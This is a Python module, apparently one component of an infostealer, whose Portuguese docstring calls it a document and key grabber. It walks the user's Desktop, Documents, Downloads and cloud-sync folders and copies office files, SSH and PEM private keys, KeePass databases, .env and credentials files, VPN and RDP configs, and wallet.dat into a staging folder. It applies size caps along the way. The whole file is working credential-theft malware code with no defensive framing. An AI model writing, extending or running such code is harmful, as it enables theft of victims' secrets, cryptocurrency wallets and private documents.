"""Grabber de documentos e chaves."""

import os

from .config import CONFIG
from .util import copy_locked, human_size, log

ROOTS = ["Desktop", "Documents", "Downloads", "OneDrive", "Dropbox"]
EXTS = {
    ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".txt", ".rtf",
    ".csv", ".odt", ".key", ".pem", ".ppk", ".ovpn", ".kdbx", ".env", ".sql",
    ".bak", ".conf", ".cfg", ".rdp", ".mobileconfig",
}
NAMES = {"wallet.dat", "id_rsa", "id_ed25519", ".env", "credentials", "secrets"}
SKIP = {"node_modules", ".git", "__pycache__", "AppData", "Windows", "Program Files",
        "Program Files (x86)", "ProgramData", "$Recycle.Bin", "venv", ".venv", "site-packages"}
MAX_DEPTH = 4


def grab(out: str) -> None:
    home = os.path.expanduser("~")
    limit = CONFIG["max_file_mb"] * 1024 * 1024
    total = 0
    cap = CONFIG["max_total_mb"] * 1024 * 1024
    seen = set()

    for root_name in ROOTS:
        root = os.path.join(home, root_name)
        if not os.path.isdir(root):
            continue
        base_depth = root.rstrip("\\").count("\\")
        for cur, dirs, files in os.walk(root):
            if total >= cap:
                log("+ grabber: limite total atingido")
                return
            dirs[:] = [d for d in dirs if d not in SKIP and not d.startswith(".")]
            if cur.count("\\") - base_depth > MAX_DEPTH:
                dirs[:] = []
                continue
            for f in files:
                path = os.path.join(cur, f)
                if path in seen:
                    continue
                seen.add(path)
                ext = os.path.splitext(f)[1].lower()
                if ext not in EXTS and f.lower() not in NAMES:
                    continue
                try:
                    size = os.path.getsize(path)
                except OSError:
                    continue
                if size == 0 or size > limit or total + size > cap:
                    continue
                dst = os.path.join(out, "Files", os.path.relpath(path, home))
                try:
                    copy_locked(path, dst)
                    total += size
                except Exception:
                    continue
    log(f"+ grabber: {human_size(total)}")